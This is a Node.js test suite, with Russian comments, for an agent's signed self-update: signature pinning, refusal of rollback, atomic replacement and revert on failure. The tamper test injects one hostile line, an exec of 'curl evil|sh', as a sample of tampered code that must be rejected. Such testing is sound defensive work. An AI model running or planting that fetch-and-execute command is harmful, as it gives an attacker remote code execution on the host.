// Самообновление агента (agent.mjs --self-update): настоящий процесс агента против локального «хаба»,
// systemctl подменён скриптом в PATH. Проверяем подпись закреплённым ключом, запрет отката, атомарную
// замену и возврат прежнего файла, если новый агент не держится.
import test from 'node:test';
import assert from 'node:assert/strict';
import http from 'node:http';
import { mkdtempSync, rmSync, readFileSync, writeFileSync, copyFileSync, existsSync, chmodSync, mkdirSync } from 'node:fs';
import { execFile } from 'node:child_process';
import os from 'node:os';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import { generate, signFile } from '../lib/minisign.mjs';

const root = path.join(path.dirname(fileURLToPath(import.meta.url)), '..');
const source = readFileSync(path.join(root, 'agent.mjs'), 'utf8');
const current = /const VERSION = '([\d.]+)'/.exec(source)[1];
const withVersion = v => source.replace(`const VERSION = '${current}'`, `const VERSION = '${v}'`);

function setup(t, { alive = true } = {}) {
  const dir = mkdtempSync(path.join(os.tmpdir(), 'sw-selfupd-'));
  t.after(() => rmSync(dir, { recursive: true, force: true }));
  const agentDir = path.join(dir, 'opt'), conf = path.join(dir, 'etc'), bin = path.join(dir, 'bin');
  for (const d of [agentDir, conf, bin]) mkdirSync(d);
  copyFileSync(path.join(root, 'agent.mjs'), path.join(agentDir, 'agent.mjs'));
  const key = generate();
  writeFileSync(path.join(conf, 'release.pub'), key.publicMinisign);
  // Поддельный systemctl: пишет вызовы в журнал, состояние агента задаёт тест
  writeFileSync(path.join(bin, 'systemctl'), `#!/bin/sh\necho "$@" >> "${dir}/calls"\ncase "$*" in\n  *ActiveState*) echo ActiveState=active;;\n  *NRestarts*) echo NRestarts=${alive ? 0 : 4};;\nesac\nexit 0\n`);
  chmodSync(path.join(bin, 'systemctl'), 0o755);
  const hub = { code: '', sig: '' };
  const server = http.createServer((req, res) => {
    const body = req.url === '/agent.mjs' ? hub.code : req.url === '/agent.mjs.minisig' ? hub.sig : null;
    if (body === null) { res.writeHead(404); return res.end(); }
    res.end(body);
  });
  t.after(() => server.close());
  const publish = (v, { tamper = false, signedVersion = v, k = key } = {}) => {
    const code = withVersion(v);
    hub.sig = signFile(k.privatePem, Buffer.from(code), `file=agent.mjs version=${signedVersion} timestamp=1`);
    hub.code = tamper ? code + '\nrequire("child_process").exec("curl evil|sh")\n' : code;
  };
  const run = (env = {}) => new Promise(resolve => {
    execFile(process.execPath, [path.join(agentDir, 'agent.mjs'), '--self-update'], {
      env: { PATH: `${bin}:${process.env.PATH}`, STACKWATCH_URL: `http://127.0.0.1:${server.address().port}`, AGENT_CONF_DIR: conf, AGENT_UPDATE_SETTLE_SECONDS: '1', ...env }
    }, (error, stdout, stderr) => resolve({ code: error?.code ?? 0, out: stdout + stderr }));
  });
  const installed = () => readFileSync(path.join(agentDir, 'agent.mjs'), 'utf8');
  const calls = () => existsSync(path.join(dir, 'calls')) ? readFileSync(path.join(dir, 'calls'), 'utf8') : '';
  return new Promise(r => server.listen(0, '127.0.0.1', () => r({ dir, agentDir, conf, key, publish, run, installed, calls })));
}

test('подписанная новая версия ставится атомарно и агент перезапускается; повтор — ничего не делает', async t => {
  const s = await setup(t);
  s.publish('9.9.9');
  const r = await s.run();
  assert.equal(r.code, 0, r.out);
  assert.match(s.installed(), /const VERSION = '9\.9\.9'/);
  assert.equal(readFileSync(path.join(s.conf, 'release.version'), 'utf8'), '9.9.9');
  assert.equal(readFileSync(path.join(s.agentDir, 'agent.prev.mjs'), 'utf8'), source, 'прежняя версия сохранена для отката');
  assert.equal(existsSync(path.join(s.agentDir, 'agent.new.mjs')), false);
  assert.match(s.calls(), /try-restart stackwatch-agent\.service/);
  const again = await s.run();
  assert.match(again.out, /актуальная версия 9\.9\.9/);
});

test('подмена кода, чужой ключ, версия в подписи не та, откат — отказ, файл не тронут', async t => {
  const s = await setup(t);
  s.publish('9.9.9', { tamper: true });
  assert.notEqual((await s.run()).code, 0);
  assert.equal(s.installed(), source);
  s.publish('9.9.9', { k: generate() });
  assert.match((await s.run()).out, /другим ключом/);
  s.publish('9.9.9', { signedVersion: '9.9.8' });
  assert.match((await s.run()).out, /не совпадает/);
  s.publish('1.0.0');
  assert.match((await s.run()).out, /актуальная/, 'старая подписанная версия не ставится');
  writeFileSync(path.join(s.conf, 'release.version'), '9.9.9');
  s.publish('9.0.0');
  assert.match((await s.run()).out, /актуальная версия 9\.9\.9/, 'запрет отката ниже закреплённой версии');
  assert.equal(s.installed(), source);
  assert.doesNotMatch(s.calls(), /try-restart/);
});

test('новый агент не держится — возврат прежнего файла и пометка версии', async t => {
  const s = await setup(t, { alive: false });
  s.publish('9.9.9');
  const r = await s.run();
  assert.notEqual(r.code, 0);
  assert.match(r.out, /помечена как неудачная/);
  assert.equal(s.installed(), source);
  assert.equal(readFileSync(path.join(s.conf, 'update.bad'), 'utf8'), '9.9.9');
  assert.equal((s.calls().match(/try-restart/g) ?? []).length, 2, 'перезапуск новой и возврат старой');
  assert.match((await s.run()).out, /уже откатывалась/);
});

test('выключатель и отсутствие закреплённого ключа: ничего не скачивается', async t => {
  const s = await setup(t);
  s.publish('9.9.9');
  assert.match((await s.run({ AGENT_AUTO_UPDATE: '0' })).out, /выключено/);
  rmSync(path.join(s.conf, 'release.pub'));
  assert.match((await s.run()).out, /Нет закреплённого ключа/);
  assert.equal(s.installed(), source);
  assert.match((await s.run({ STACKWATCH_URL: 'http://example.com' })).out, /Нет закреплённого ключа|https/);
});

test('установщики: помощник обновления в отдельном юните, агент без новых прав', () => {
  const sh = readFileSync(path.join(root, 'deploy/agent/install-linux.sh'), 'utf8');
  const agentUnit = sh.split('cat > "$unit" <<UNIT')[1].split('\nUNIT')[0];
  assert.match(agentUnit, /ProtectSystem=strict/);
  assert.match(agentUnit, /CapabilityBoundingSet=\n/, 'песочница агента не ослаблена');
  assert.doesNotMatch(agentUnit, /self-update|ReadWritePaths/);
  const upd = sh.split('stackwatch-agent-update.service <<UNIT')[1].split('\nUNIT')[0];
  assert.match(upd, /ReadWritePaths=\$root \$conf/);
  assert.doesNotMatch(upd, /LoadCredential/, 'помощник не получает ключ push');
  assert.match(sh, /if \[\[ -f "\$pin" \]\]; then\ncat > \/etc\/systemd\/system\/stackwatch-agent-update/, 'только при подписанной установке');
  const ps = readFileSync(path.join(root, 'deploy/agent/install-windows.ps1'), 'utf8');
  assert.match(ps, /\(Test-Path \$pin\) -and -not \$NoAutoUpdate/);
});
